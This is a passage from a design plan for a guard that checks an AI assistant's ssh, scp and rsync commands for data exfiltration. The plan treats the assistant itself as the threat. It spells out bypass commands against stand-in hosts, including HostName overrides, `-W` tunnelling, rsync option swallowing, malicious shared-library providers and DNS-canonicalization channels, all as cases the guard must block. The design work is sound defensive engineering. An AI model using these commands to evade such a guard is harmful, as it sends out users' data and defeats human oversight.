This is conservative: it refuses the rare `write-config; ssh` one-liner rather than
trusting a scan the same line can invalidate. Regression tests exercise both
`printf … > ~/.ssh/config; ssh amd-halo`, the absolute-`Include`-target write,
the command-substitution form, the ssh command's own redirection into the chain,
and `scp amd-halo:/tmp/config ~/.ssh/config; ssh amd-halo` (all blocked, no
sentinel). Residual limits — a
*concurrent* writer that races the scan and the `ssh -G` reread, which single-line
analysis cannot see — are noted in Open questions.

### Command-line `-F` tilde and the lexer (review follow-up)

Step 3 distinguishes an **unquoted** command-line `-F ~/…` (the shell expands
`~` via the command's `$HOME` before `ssh` starts) from a **quoted**
`-F '~/…'` (the `~` reaches `ssh`, which expands it via the passwd home). That
distinction is only observable if the tokeniser preserves each token's quoting
— and it does **not** today: `_tokenize` in `exfil_bash_lex.py` runs
`shlex.shlex(command, posix=True)`, which strips quotes before any token is
returned, so `-F ~/.ssh/config` and `-F '~/.ssh/config'` arrive as byte-identical
tokens. The flat `list[str]` the lexer returns carries no quoting metadata, and
nothing downstream (`_ssh_positionals`, `match_flag`) can recover it. `is_glob_or_brace`'s
own docstring records the same limitation for metacharacters: "The tokenizer has
already removed quoting, so a quoted literal metacharacter is treated the same
way." So the step-3 quote-aware `-F` tilde contract is **not implementable with
the current lexer**, and the Scope must fund one of two resolutions — this is a
real gap in the plan as previously written, not a free consequence of the
existing code:

- **Resolution A (preserves the quote-aware contract): extend the lexer to carry
  each token's tilde-expansion state.** `_tokenize` (and the `_split_operators`
  pass over its output) would return, alongside each token, **whether the shell
  performed tilde expansion on a leading `~`/`~user`** — not merely whether the
  `~` was inside quotes. A bare "was it quoted" boolean is insufficient, because
  the shell leaves the `~` intact (unexpanded, reaching `ssh` for passwd-home
  expansion) in more cases than quoting: a backslash-escaped `-F \~/alt`, and a
  partially-quoted spelling where the leading `~` is not in tilde-expansion
  position, both reach `ssh` with the `~` intact even though the `~` character
  itself was not "inside quotes". Classifying those as shell-expanded would scan
  them under the shell's `HOME` while `ssh` expands via the passwd home, so the
  scan and `ssh -G` would read different files. The metadata must therefore
  record the actual outcome — shell-expanded (an absolute path reaches `ssh`) vs
  `~`-preserving (the `~` reaches `ssh`) — which is exactly what step 3 needs to
  pick the shell-`HOME` vs passwd-home expansion. Because the tokeniser output
  feeds every program check in the guard,
  this is an interface change with several consumers; it must be made additive (a
  parallel metadata list, or a token wrapper the existing consumers ignore) so the
  curl/wget/git paths are unaffected. **If the lexer cannot reproduce the shell's
  tilde-expansion decision precisely for every spelling (quoted, escaped,
  partially quoted), Resolution B is the required safe fallback — a lossy
  boolean approximation is not acceptable, since it would silently scan the
  wrong file.** This keeps the behaviour the success
  criteria describe (a shell-expanded `-F ~/alt` resolved at the inherited
  `HOME`; a `~`-preserving `-F '~/alt'` or `-F \~/alt` at the passwd home).
- **Resolution B (fail-closed, no lexer change): block any tilde-bearing
  command-line `-F`.** A command-line `-F` value whose first path segment begins
  with `~`/`~user` is treated as content uncertainty and **blocks** — the scanner
  cannot prove which expansion layer applies without the quoting the lexer
  discarded, exactly as it already blocks a `-F "$CFG/alt"` it cannot reproduce.
  This needs no lexer work and stays strictly fail-closed, at the cost of refusing
  a legitimate `ssh -F ~/.ssh/alt alias` outright (the user can pass an absolute
  `-F` path to avoid the block).

The approver should choose (recorded as Open question #9). If Resolution B is
taken, decision #36, resolver step 3's tilde paragraph, and the command-line
`-F` success criterion must be restated as "tilde-bearing `-F` blocks" rather
than "unquoted resolves / quoted uses passwd home"; if Resolution A is taken, the
lexer token-metadata change is a required, cross-cutting part of the Scope (named
in Scope item 1). Either way the plan no longer silently assumes a lexer
capability that does not exist.

### Faithful resolution and its options (thread #1 — the exact forwarding contract)

`ssh -G` honours the same config-selecting options the real command would, so the
resolver must pass through the ssh options that select which host config applies,
while never passing through an option that could itself route the session or execute
a command. `_ssh_positionals(argv, _SSH_VALUE_FLAGS)` already collects the option
pairs as `(flag, value)` in both the separate (`-o HostName=x`) and attached
(`-oHostName=x`, which `_ssh_positionals` splits into `("-o", "HostName=x")`)
spellings, and `-F file` / `-Ffile` likewise. The contract is therefore stated over
those normalised pairs — **restricted to the option region and kept in command-line
order**, as the next subsection defines.

**Option region and order (review follow-up).** `_ssh_positionals` scans the
*whole* argv: every option-like token anywhere becomes an option pair, including
tokens of the remote command. That is not OpenSSH's grammar, and forwarding its
output would make `ssh -G` resolve a different route than the real command:

- **ssh parses options on both sides of the destination, then stops.** `ssh.c`
  parses options, takes the first non-option as the destination, and — unless
  `--` ended option parsing — parses options again from the token after it; the
  next non-option begins the remote command, and everything from there on is
  command data. So in `ssh evil-alias true -o HostName=amd-halo`, the `-o` is an
  argument to `true` on the remote host, but today's parser reports it as an
  option. Forwarding it would make `ssh -G -o HostName=amd-halo evil-alias`
  report `amd-halo` and **allow** a command that connects to `evil-alias` — a
  bypass. The resolver must therefore build its option list from the **option
  region** only: the tokens before the destination plus the options directly
  after it, up to the first non-option or `--`. Option-like tokens in the remote
  command are never forwarded. (The command-executing `-o` refusal keeps scanning
  the whole argv as it does today — fail closed, no regression. Removing the
  immediate per-hop `-J` loop drops no check either: it is removed only for the
  *option-region* `-J` hops, which are resolved instead; a `-J` value that falls
  in the *remote-command region* is command data ssh never acts on as a jump, but
  to stay no-less-strict than today a separate whole-argv pass still hands each
  such out-of-region `-J` value to the literal `_require_lab`, exactly as today's
  option loop does. So `ssh evil-host true -J amd-halo` keeps its literal
  `_require_lab(amd-halo)` on the remote-region hop while `evil-host` is resolved
  and checked as the destination — nothing stops being checked.)
- **Order decides the login user.** OpenSSH sets the user from whichever of `-l`
  and `user@` it parses *first*: `ssh -l alice bob@host` logs in as `alice`, and
  `ssh bob@host -l alice` as `bob`. (The reviewer read the trailing `-l` as
  remote-command data; it is in fact parsed as an option, but loses to the
  earlier `user@`, so the mismatch is real either way.) Placing every forwarded
  option before the destination would turn the second form into
  `ssh -G -l alice bob@host` and resolve `Match user alice` for a command that
  logs in as `bob`. Command-line `-o` values are first-wins in the same way. So
  `ssh -G` receives the option region **in its original order with the
  destination at its original position** (`ssh -G <pre-options> <dest>
  <post-options>`), not the options hoisted in front of it; `ssh -G` re-parses
  post-destination options exactly as `ssh` does.
- **scp and sftp: block an option after the first operand.** Whether an option
  after an operand is parsed depends on which `getopt` the build links: OpenSSH's
  bundled BSD `getopt` stops at the first operand, while a permuting system
  `getopt` (glibc's, when the build uses it) would still parse it. The option
  region of `scp f amd-halo-ci:/x -o HostName=amd-halo` therefore cannot be
  derived from the command text alone. Rather than guess, an option-like token
  after the first operand of an scp/sftp command **blocks** as ambiguous, before
  resolution. (On a stop-at-first-operand build such a command treats `-o` as a
  file name, so the block refuses little that is legitimate.)
- **rsync forwards nothing** (below), so its option region does not reach
  `ssh -G`.

The regression tests cover `ssh evil-alias true -o HostName=amd-halo` (blocked:
the `-o` is not forwarded, `evil-alias` resolves to a non-allowlisted host),
`ssh bob@amd-halo-ci -l alice` with a `Match user alice` route to `amd-halo` and
a `Match user bob` route to a non-allowlisted host (blocked: resolved as `bob`),
`scp f amd-halo-ci:/x -o HostName=amd-halo` (blocked as ambiguous), and
`ssh evil-host true -J amd-halo` (the remote-region `-J amd-halo` still reaches
the literal `_require_lab` through the whole-argv pass, and the command is
blocked on the resolved `evil-host`, not on a skipped `-J`).

**Forwarded to `ssh -G` (verbatim, both spellings):**

- `-F <configfile>` — the config file selector. Forwarded as `-F <value>`.
- `-l <user>` — the login name, **for `ssh` only**. Forwarded as `-l <value>`,
  and a `user@` prefix on the destination is kept (step 4), because SSH config
  matching keys on the login user through `Match user`; dropping it would let a
  `Match user` block add a `ProxyJump` or rewrite `HostName` that resolution never
  sees. **`-l` is not forwarded for `scp` or `sftp`**: in those programs `-l` is a
  bandwidth-limit option (`scp -l limit`), not a login name, so forwarding
  `scp -l 10 alias:/f` as `ssh -G -l 10 alias` would resolve under a bogus
  `Match user 10` the real scp never uses — missing, not catching, a user-specific
  route. scp/sftp resolve under the current login user unless a `user@`
  destination prefix selects one (which is preserved for them — see the
  user-preservation note below and step 4); their forwarded set is the shared
  `-F`/`-o` only, with `-l` read as a value flag by their own per-program table
  (so its argument is not misparsed) but never passed to `ssh -G`.
- Every `-o <key>=<value>` whose `<key>` is **not** in the rejected set below.
  This deliberately forwards *all* host/config-selecting keys — `HostName`,
  `Port`, `User`, `HostKeyAlias`, and any other not carved out below — rather
  than an allow-enumerated subset, because under-forwarding is
  the risk: dropping `-o HostName=` reopens the `ssh -o HostName=evil.example
  amd-halo` hole (the guard would resolve `amd-halo` while the real ssh connects to
  `evil.example`). Forwarding a host/config-*selecting* `-o` to `ssh -G` can only
  change the *reported* effective config, which is precisely what the guard must
  see. That claim is about **which host is resolved**, not about everything a
  forwarded `-o` can make the real ssh do: the forwarding/control keys
  (`LocalForward`, `RemoteForward`, `DynamicForward`, `Tunnel`/`TunnelDevice`,
  `ControlMaster`/`ControlPath`) open channels to endpoints `ssh -G` reports but
  the guard never allowlist-checks, and `RemoteCommand` runs a command on the
  resolved host. Those are not in the rejected set below and this plan does not
  add them; they are classified under "Not inert" below. The provider keys
  (`PKCS11Provider`, `SecurityKeyProvider`) are a different case: they make the
  real ssh load an attacker-named shared library, so this plan **does** add them
  to the rejected set below rather than leaving them forwarded or Not-inert.

  **Exception — a config-source-adding `-o` key is refused, not forwarded.** The
  "can only change the reported config" argument holds for host/config-*selecting*
  keys; it fails for a key that adds a configuration-file *source* `ssh -G` would
  read but the static scan (step 3) never inspected — forwarding that would
  reintroduce the `Match exec`/command-directive gap through a file the scan could
  not see. The config-source keyword is `Include`. Current OpenSSH rejects
  `Include` supplied as a command-line `-o` ("Include directive not supported as a
  command-line option"), so such a command already fails before the guard; but the
  resolver refuses an `-o Include=…` (case-insensitive, both spellings) before
  resolution regardless, so the contract does not rely on that OpenSSH behaviour,
  and any future file-adding `-o` key joins this refused set. A refused
  config-source `-o` blocks, like a routing `-o`.

  **Exception — the hostname-canonicalization keys are rejected, not forwarded
  (review follow-up).** `CanonicalizeHostname` (`yes`/`always`) and
  `CanonicalDomains` are host/config-*selecting* in that they change which
  `HostName` ssh ends up with, but they are not inert to *resolution* the way the
  other selecting keys are. OpenSSH performs hostname canonicalization —
  appending each `CanonicalDomains` suffix and doing a DNS lookup to test it —
  **before** `ssh -G` dumps the effective config, and `ssh -G` runs that step. So
  forwarding an attacker's `-o CanonicalizeHostname=yes -o CanonicalDomains=evil.example`
  (or honouring the same keys found in the scanned config) would make the
  **resolver's own** `ssh -G` issue DNS queries for `<alias>.evil.example` —
  network activity to an endpoint the guard never allowlist-checks, and a channel
  an assistant can encode data into. That is a resolution-time vector the base
  branch does not have (it runs no `ssh -G` at all), so the "no new vector" claim
  fails unless resolution performs no canonicalization. The resolver therefore
  **refuses**, before resolution, a command-line `-o CanonicalizeHostname=` set to
  anything but `no`, and any `-o CanonicalDomains=` or
  `-o CanonicalizePermittedCNAMEs=` (a block, like a routing `-o`); and the step-3
  scan adds the same keys to the directives it blocks on, so a config that enables
  canonicalization blocks the command rather than being resolved through a
  DNS-performing `ssh -G`. Forcing `-o CanonicalizeHostname=no` on the resolver
  call instead was rejected: a command-line `no` would suppress a canonicalization
  the real ssh still performs, so the resolver could clear an allowlisted host
  while the real ssh canonicalizes to a different, unchecked one — not fail-closed.
  Blocking is. (Open question #11.)

**Rejected before resolution (raise a block; never forwarded) — case-insensitive,
both spellings:**

- `-o ProxyCommand=…` and `-o ProxyJump=…` — routing (already refused today).
- `-o LocalCommand=…` and `-o PermitLocalCommand=yes` — local command execution
  (already refused today).
- `-o KnownHostsCommand=…` — command execution during host-key lookup (to be
  **added** to the existing refusal regex; it is a command-executing `-o` form the
  current regex misses).
- `-o CanonicalizeHostname=` (any value but `no`), `-o CanonicalDomains=…` and
  `-o CanonicalizePermittedCNAMEs=…` — hostname canonicalization, which makes the
  resolver's own `ssh -G` perform a DNS lookup per suffix during resolution (see
  the canonicalization exception above). Refused before resolution and blocked in
  the step-3 config scan.
- `-o PKCS11Provider=…` and `-o SecurityKeyProvider=…` — provider options that
  make the real ssh `dlopen` an attacker-named shared library (a PKCS#11 token
  driver / FIDO middleware), i.e. local code execution in the ssh client process.
  `ssh -G` does **not** load the provider, so resolution never classifies it, and
  the static config scan looks only for command-executing/canonicalization
  directives, not these keys. Left unrejected,
  `ssh -o PKCS11Provider=/evil.so amd-halo-ci` would resolve the alias and be
  **allowed** while the real ssh loads `/evil.so` — resolution newly-allowing an
  alias that literal matching blocked, which is a new vector. So the resolver
  **refuses** both keys before resolution (a block, both spellings,
  case-insensitive), and the step-3 config scan adds them to the keys it blocks on
  so a config setting them blocks too. Unlike the forwarding/control gap (Open
  question #7, left at the base branch's literal decision), these execute local
  code, so the plan blocks them outright rather than leaving an allowlisted-literal
  residual.
- `-J <hops>` — **not** rejected, and **no longer** matched by the immediate
  per-hop `_require_lab` loop *for hops in the option region* (that call is
  removed for them — see the `_check_ssh_family` change above). Each option-region
  hop is collected into the destination list and expanded through
  `_resolve_ssh_destination` (so a jump-host *alias* is resolved like any other
  destination, and each hop's own `ProxyJump` chain is followed under the step-7
  depth/cycle bound) *before* `_require_lab`, so `ssh -J amd-halo-ci amd-halo`
  resolves the alias rather than rejecting it against the literal allowlist. A
  `-J` value that lands in the *remote-command region* is not a jump ssh acts on,
  but a separate whole-argv pass still passes it to the literal `_require_lab`
  (see "Option region and order"), so the removal of the immediate loop never
  leaves a `-J` token unchecked.

The forwarded `-o`/`-F`/`-l` set above applies to resolving the **primary**
destination only. A `-J`/`ProxyJump` hop is resolved with the hop-specific
option set of step 7 — the shared `-F` but **none** of the target's `-o`
host-selecting values or its `-l`/`user@` login — because OpenSSH does not apply the target's `-o
HostName=…` to the jump connection, and forwarding it would let a target
override clear a non-allowlisted hop.

The `ssh` `-l <user>` login name **is** forwarded (together with a `user@` prefix
on the destination): SSH config matching keys on the login user through
`Match user`, so `-l`/`user@` select which config applies and dropping them would
let a `Match user` hop route past the allowlist — see resolver step 4. The
`user@` prefix on a destination is preserved for **every** ssh-backed family
member, not only `ssh` (see "User preservation across the family" below).

The genuinely inert transport flags on the command line (`-p` port, `-i`
identity file, …) are neither forwarded nor rejected — they do not select which
config applies, so they do not change which host `ssh -G` reports, and they do
not route the session elsewhere.

**Not inert — a pre-existing forwarding/tunnelling gap this plan does not close
(review follow-up).** The SSH *forwarding and control* options are a different
matter and must **not** be described as harmless: `-W <host:port>` makes the
connection's effective payload target `host:port` (the positional host becomes a
bastion); `-L`/`-R`/`-D` open local/remote/dynamic forwarding channels that can
carry data to an arbitrary endpoint; and `-O`/`-S` drive a control socket. The
same capabilities are reachable through `-o` keys outside the rejected set —
`-o LocalForward=`, `-o RemoteForward=`, `-o DynamicForward=`, `-o Tunnel=`/
`-o TunnelDevice=`, `-o ControlMaster=`/`-o ControlPath=` — and through the same
directives written in a config file, which the step-3 scan does not look for
(it looks only for command-executing directives). None of these change which
host `ssh -G` *reports*, so alias resolution neither reads nor affects them — but
they route or tunnel traffic independently of the resolved host. Today's guard
already lists `-W`/`-L`/`-R`/`-D`/`-O`/`-S` in `_SSH_VALUE_FLAGS` (so their
values are consumed) yet the option loop acts only on `-o`, `-J` and `scp -S`,
and its `-o` regex refuses only `ProxyCommand`/`ProxyJump`/`LocalCommand`/
`PermitLocalCommand`, so `ssh -W evil.example:443 amd-halo` and
`ssh -o LocalForward=8080:evil.example:443 amd-halo` are both **allowed** on the
base branch while ssh tunnels to `evil.example:443` through the allowlisted
`amd-halo`. (`-o RemoteCommand=` is different in kind: it runs a command on the
resolved host, exactly as a positional `ssh amd-halo 'cmd'` does, so once that
host is allowlisted it is not a routing gap and needs no refusal of its own.) For an
**allowlisted literal** destination this is a **pre-existing** gap, identical on the
base branch — the same category as the untrusted-family-executable gap (step 2, Open
question #2). It is **not** independent of alias resolution, though: an earlier draft
said resolving the positional host "does not make it worse", which was false —
`ssh -W evil.example:443 amd-halo-ci` is blocked on the base branch only because the
alias is not a literal allowlisted name, and resolution alone would allow it. That
newly-allowed path is closed in this plan by resolver step 6 ("Forwarding and control
never ride on an alias"): with forwarding or control present, every literal
destination token must also be allowlisted, so the decision is never more permissive
than the base branch's. This plan does not close the remaining allowlisted-literal
case and must not claim the resolver makes these flags safe. Closing it (reject
the forwarding/control options, or allowlist-check the forwarded/`-W` endpoint
host) is scoped to a separate task, `eccc457e-9047-47c8-8f1d-d87e271e176c`, and
recorded as Open question #7 for the approver to decide whether to fold in here.

**User preservation across the family (review follow-up).** Resolver step 4 keeps
a `user@` prefix so `ssh -G` resolves under the same login user `Match user`
keys on. For `ssh` the user rides on the positional host, which reaches the
resolver intact. For `scp`, `sftp` and remote-shell `rsync`, however, the
destination is a remote spec (`user@host:path`) that today's parser reduces to the
bare host: `_REMOTE_SPEC` captures only the host group (its `(?:…@)?` user part is
non-capturing and the code reads `.group(1)`), so `scp attacker@amd-halo-ci:/f`
and `rsync attacker@amd-halo-ci:dst` arrive at the resolver as `amd-halo-ci` with
the user already stripped — and would resolve as the default user, missing a
`Match user attacker` `ProxyJump`/`HostName` route exactly as a dropped `ssh`
`user@` would. So the remote-spec parser must **retain the authority/user** for
every ssh-backed member (capturing the optional `user@` and handing the resolver a
`user@host` token, `:port`/path still stripped), not only for the `ssh`
positional. The URI forms lose the user the same way through a second path:
`_check_ssh_family` sends a `://` token to `_extract_hosts_from_url`, which
returns `urlparse(token).hostname` and drops `parsed.username`, so
`scp scp://attacker@amd-halo-ci/f` and `sftp sftp://attacker@amd-halo-ci/`
would also resolve as the default user. (For `ssh` the positional is taken
whole, so `ssh ssh://attacker@amd-halo-ci` must likewise be split into
`user@host` before resolution rather than handed to `ssh -G` as an opaque token
or stripped to the host.) The resolver's input for an `ssh://`/`scp://`/
`sftp://` destination is therefore built from the URI authority as
`username@hostname` (port dropped), not from `hostname` alone; rsync's
`rsync://` stays a daemon URL and is never resolved. Changing
`_extract_hosts_from_url` itself is not the fix — the curl/wget path, which is
out of scope, shares it and wants only the host — so the ssh-family branch reads
the authority for its own URI tokens. Regression cases cover
`scp attacker@amd-halo-ci:/f`, `rsync attacker@amd-halo-ci:dst`,
`scp scp://attacker@amd-halo-ci/f` and `sftp sftp://attacker@amd-halo-ci/`
whose `Match user attacker` route is non-allowlisted (blocked). Daemon-mode (`host::module`) rsync is still never
resolved (it does not read ssh config), so its user part is irrelevant.

**The contract is per program, not per family (review follow-up).** Today
`_check_ssh_family` parses every ssh-family program with the one ssh table
`_SSH_VALUE_FLAGS`, which is right for ssh only:

- **ssh, scp, sftp** — `-F <file>` and `-o <opt>` mean the same thing to all three,
  so the shared part of the forwarded set applies. But `-l` does **not**: it is
  ssh's login name only, forwarded for `ssh`, while for scp it is a bandwidth limit
  (`scp -l limit`) and for sftp it is not a login option either — so `-l` is
  forwarded as a login name for `ssh` alone (see the `-l` bullet above). scp and
  sftp take different *other* value flags (for example scp's `-l limit`,
  `-P port`, `-S program`; sftp's `-b batchfile`, `-D server_path`, `-P port`,
  `-s subsystem`), so each needs its own value-flag table for `_ssh_positionals`
  rather than ssh's — both so a value is not misread as a positional (or the
  reverse), and so scp/sftp `-l` is consumed as a value flag yet never handed to
  `ssh -G`.
- **rsync — forward nothing.** rsync's `-F` (filter-rule shorthand), `-o`
  (`--owner`), `-p`, `-l`, `-D`, `-c`, `-b`, `-m`, `-S`, `-E`, `-I`, `-P`, … are
  rsync switches with no argument and no meaning to ssh. rsync passes options to
  ssh only through `-e`/`--rsh`/`RSYNC_RSH`, which are already refused, so the
  resolver runs `ssh -G <host>` with **no** forwarded options for an rsync
  destination; `rsync -F src amd-halo-ci:dst` must not become
  `ssh -G -F src amd-halo-ci`.

  **Daemon-mode (`::`) rsync destinations are never resolved.** `_REMOTE_SPEC`
  matches one *or two* colons (`::?`), so it captures the remote-shell
  `host:path` and the rsync-daemon `host::module` forms with the same host
  group, and `rsync://` is handled as a URL. Daemon mode does **not** start ssh
  and does not read ssh config, so alias resolution must not apply to it:
  resolving `evil-alias::module` through `ssh -G` could report an allowlisted
  `hostname` while rsync connects to the literal daemon host `evil-alias`,
  turning resolution into a bypass. The resolve-then-require pass therefore sends
  only **remote-shell** rsync destinations (a single colon, and not an `rsync://`
  URL) through `_resolve_ssh_destination`; a `::` or `rsync://` destination keeps
  today's literal match against the token's own host. The rsync parser must
  record which colon form matched (the current single capture group does not), so
  the pass can tell a daemon destination from a remote-shell one; a regression
  case covers `rsync src amd-halo-ci::module` being literal-matched, not
  resolved.

**Prerequisite: rsync's destinations must be parsed with rsync's own option
table.** Because `_SSH_VALUE_FLAGS` is applied to rsync, the token after any of
those switches is swallowed as the switch's "value": by reading the code,
`rsync secret -o evil.example:/tmp/` yields no remote spec, no `_require_lab` call,
and is allowed today, although rsync (which permutes options) copies `secret` to
`evil.example`. That is a live bypass independent of aliases, tracked as tracker
task `6b5e109d-3bce-4e93-aecf-98be2fd954c9`; it should land first (or in the same
change), because the resolver can only resolve the destinations the parser finds.

The regression tests (see Success criteria) must cover the attached and separate
spellings of both a forwarded `-o` (`-o HostName=` and `-oHostName=`) and `-F`
(`-F file` and `-Ffile`), and the rejection of each command-executing `-o` form.

### Why this is not a new exfiltration vector

The resolver runs `ssh -G` only when the command itself runs the `ssh` found on
`PATH` (a bare `ssh`/`scp`/`sftp`/`rsync`, never a path-qualified program), only
when that ssh is a system binary, only when neither `HOME`/`PATH` nor any
loader/local-helper variable (`LD_PRELOAD`, `SSH_ASKPASS`, …) is changed
for the command (leading, set earlier on the line, or through a `source`/`.`),
only when no uid-changing wrapper (`sudo`/`doas`) runs the command as another
user, and in the command's own working directory — reading the per-user config from the
passwd home exactly as `ssh -G` does — so it reads the same `~/.ssh/config`,
`-F` file and system config the real command reads (the system config derived from
the binary that resolves, which for scp/sftp is their own compiled-in ssh helper, and
options forwarded from the option region in their original order). Under those conditions an
environment that could make `ssh -G` report a false hostname already controls
where the real `ssh` connects, so resolution introduces no discrepancy an
attacker could exploit; whenever one of the conditions does not hold, the
resolver does not run and today's literal match decides (or the command is
blocked). The guard's existing fail-closed posture is preserved: resolution only
ever *adds* a block (a bad HostName, ProxyJump or ProxyCommand) or defers to the
literal match it replaces.

"No new vector" is the precise claim, and it is narrower than "fail closed in
every respect". Two pre-existing gaps it does **not** close, both identical on
the base branch and both independent of alias resolution:

- When the resolver falls back to the literal match because the PATH-selected
  ssh-family binary is untrusted (outside `SYSTEM_PREFIXES`), the command is
  still *allowed* for an allowlisted host even though the untrusted binary runs —
  tracked as tasks `8a5be352-003a-4c2c-955d-5e913f4ca625` and
  `dfed2140-25dc-4290-b718-b41d0561236b` (see step 2 and Open question #2).
- The SSH forwarding/control options (`-W`, `-L`, `-R`, `-D`, `-O`, `-S`, their
  `-o LocalForward`/`RemoteForward`/`DynamicForward`/`Tunnel`/`ControlPath`
  spellings, and the same directives in a config file) tunnel or route traffic to endpoints the guard never allowlist-checks, so
  `ssh -W evil.example:443 amd-halo` reaches `evil.example` through the
  allowlisted bastion — tracked as task
  `eccc457e-9047-47c8-8f1d-d87e271e176c` (see "Faithful resolution" and Open
  question #7). Resolution would have widened this one from allowlisted literals
  to every alias that resolves to one (`ssh -W evil.example:443 amd-halo-ci`);
  resolver step 6 keeps such commands at the base branch's literal decision, so
  the gap stays exactly as wide as it is today.

Resolution does not make either worse; it also does not fix either. They are
named here so the "no new vector" claim is not misread as "fail closed in every
respect".

One caveat qualified this during review and is now **resolved** (thread #3): `ssh
-G` evaluates `Match exec` config blocks, running the `exec` predicate's command
while it builds the effective config, so a config that defines `Match exec` would
make resolution run a local command — and because the guard's threat model is the
assistant itself, an assistant that writes its own `~/.ssh/config` with a `Match
exec` directive could have the guard execute that command via the resolution call
even on a destination the guard ultimately blocks, where the real `ssh` would never
run it. (`ProxyCommand`, `LocalCommand` and `KnownHostsCommand` are not run by
`ssh -G` — it starts no session and does no host-key lookup — but they are scanned
for and blocked all the same, because the real invocation would honour them.) The
resolution is the step-3 static config scan: `ssh -G` is invoked **only** on a config
proven free of command-executing directives; a config found to carry such a directive is
**blocked outright** (never resolved, and — crucially — never let through by literal
fallback even when the token is itself an allowlisted name), and only a genuinely
absent config chain falls back to the literal match — a config that is present but
cannot be fully read or parsed also blocks. So resolution adds **no**
new path that executes an assistant-controlled command; it only ever *adds* a block
(a bad HostName, ProxyJump, ProxyCommand, or a command-executing config directive) or
defers to the literal match it replaces.

A second resolution-time vector is closed the same way (review follow-up): with
`CanonicalizeHostname` enabled, `ssh -G` canonicalizes the destination — a DNS
lookup against each `CanonicalDomains` suffix — **before** it dumps the config, so
an attacker's canonicalization keys, on the command line or in the scanned config,
would make the resolver's own `ssh -G` query an attacker-chosen domain (a network
channel the base branch, which runs no `ssh -G`, does not open). The resolver
refuses those keys on the command line and the step-3 scan blocks a config that
enables canonicalization, so `ssh -G` never performs that lookup; see the
canonicalization exception under "Faithful resolution" and Open question #11. With
both the command-execution and the canonicalization paths blocked, `ssh -G`
performs no network I/O to an unallowlisted endpoint during resolution.

### Testing seam

The tests need deterministic `ssh -G` output without a real SSH config. The
faithful, least-mocking approach: the fixture writes a small fake `ssh`
executable into a temp directory and prepends it to `PATH` for the duration of the
test, so `shutil.which("ssh")` finds it and it emits canned `-G` output keyed on
the alias argument (and exits non-zero for the "resolution failure" case). This
exercises the real subprocess path end to end. Because step 2 refuses to run an
ssh outside `SYSTEM_PREFIXES`, and the fixture's temp directory is outside them,
the trusted-location rule needs a seam: keep the trusted prefixes in one
module-level name the resolver reads (the `SYSTEM_PREFIXES` relocated to
`exfil_bash_lex.py`; see "Module dependency direction"), and locate ssh through
one module-level function (the `shutil_which` wrapper relocated to the same
module, as `exfil_bash_dispatch` already uses one), so a test can add the
fixture directory for its duration. One test must leave the seam alone and prove
the converse: a fake `ssh` placed first on `PATH` outside the trusted prefixes is
**not executed** (its sentinel file is never created) and the literal match
decides.

**The config roots need their own seam too.** The fake `ssh` alone cannot drive
the success path: the resolver scans the passwd-home `~/.ssh/config` and
the derived system config *before* it runs `ssh -G`, and when that chain is absent it
takes the literal fallback and never invokes the fake binary — so an
alias-to-allowlisted or config-scan test would neither reach resolution
deterministically nor be isolated from the CI runner's real SSH configuration.
`GuardFixture` builds a temp repository, not the user's passwd-home config, and
`HOME` cannot be redirected to a fixture (step 1 refuses a `HOME` override and
step 3 reads the passwd home, not `$HOME`). So the resolver must read its config
roots — the passwd-home base that `~` expands to, and the system-config path —
through module-level names (as it locates `ssh` through one module-level
function; the system-config name is the function that derives the path from the
resolving binary, which the general tests replace and the derivation tests leave
in place over fake binaries), and the fixture points **both** at an isolated config tree for the
test's duration, writing the alias's `~/.ssh/config`, any `-F` file, and an empty
system-config file there. The tests then assert on a fully controlled config
chain — the system config is explicitly neutralised (an empty fixture file),
never the runner's — and the resolution path runs deterministically.

A new sibling module is used rather
than extending `test_exfiltration_guard_check.py`, which is already 1591 lines
against the 1600-line hard limit; the existing `test_exfiltration_guard_transport.py`
establishes the sibling-module-on-shared-`GuardFixture` pattern, and CI already
discovers `test_exfiltration_guard_*.py`.

## Success criteria

A reviewer confirms the task is done when:

- `ssh amd-halo-ci`, where the fake config maps `amd-halo-ci`'s HostName to the
  allowlisted `amd-halo`, is **allowed** — the originally reported case.
- `ssh evil-alias`, mapping to a non-allowlisted HostName, is **blocked** with the
  existing "not an allowlisted lab host" reason.
- An alias whose `ProxyJump` resolves to a non-allowlisted host is **blocked**
  (and, symmetrically, a `ProxyCommand`-bearing alias is blocked as unverifiable).
- `ssh -o HostName=evil.example amd-halo`, where the command line overrides the
  resolved host to a non-allowlisted one, is **blocked** — the host/config-selecting
  `-o` option is forwarded to `ssh -G`, so the guard checks `evil.example`, not the
  positional `amd-halo`. (This case is **allowed** on the base branch, so it is the
  regression test for the forwarding contract in "Faithful resolution".) The
  **attached** spelling `ssh -oHostName=evil.example amd-halo` is blocked the same
  way, and `-F file` / `-Ffile` both reach `ssh -G` as the config selector.
- The remote user is preserved through resolution: `ssh attacker@amd-halo-ci`,
  where a `Match user attacker` block in the config adds a `ProxyJump` to (or
  rewrites `HostName` to) a non-allowlisted host, is **blocked** — the `user@`
  prefix (and an explicit `-l attacker`) is forwarded to `ssh -G`, so the guard
  resolves under the same login user the real command uses, rather than
  resolving `amd-halo-ci` as the default user and clearing it. The same
  destination without the `Match user` route resolves and is allowed/blocked on
  the resolved host as usual. The user is preserved for **scp and rsync** too, not
  only ssh: `scp attacker@amd-halo-ci:/f` and `rsync attacker@amd-halo-ci:dst`,
  whose `Match user attacker` route resolves to a non-allowlisted host, are
  **blocked** (the parser retains the `user@` on the remote spec rather than
  dropping it via `_REMOTE_SPEC.group(1)`), while scp/sftp's `-l` bandwidth-limit
  flag is **not** forwarded as a login name — `scp -l 10 amd-halo-ci:/f` resolves
  under the current login user, not a bogus `Match user 10`.
- Each command-executing `-o` form is **rejected before resolution**:
  `-o ProxyCommand=…`, `-o ProxyJump=…`, `-o LocalCommand=…`,
  `-o PermitLocalCommand=yes`, and the newly-added `-o KnownHostsCommand=…`, in both
  the separate and attached spellings and case-insensitively.
- Hostname canonicalization is **refused before resolution** and **detected in the
  config scan**, so the resolver's `ssh -G` never performs a canonicalization DNS
  lookup: `ssh -o CanonicalizeHostname=yes -o CanonicalDomains=evil.example
  amd-halo-ci` is **blocked** (both spellings, case-insensitively), and
  `ssh amd-halo-ci` whose scanned config carries `CanonicalizeHostname yes` with a
  `CanonicalDomains` is **blocked** with no `ssh -G` run — tested so that a fake
  `ssh` that would record any DNS query it was asked to make records none.
- A provider option that would load an attacker-named shared library is
  **refused before resolution** and **detected in the config scan**:
  `ssh -o PKCS11Provider=/tmp/evil.so amd-halo-ci` is **blocked** (both spellings,
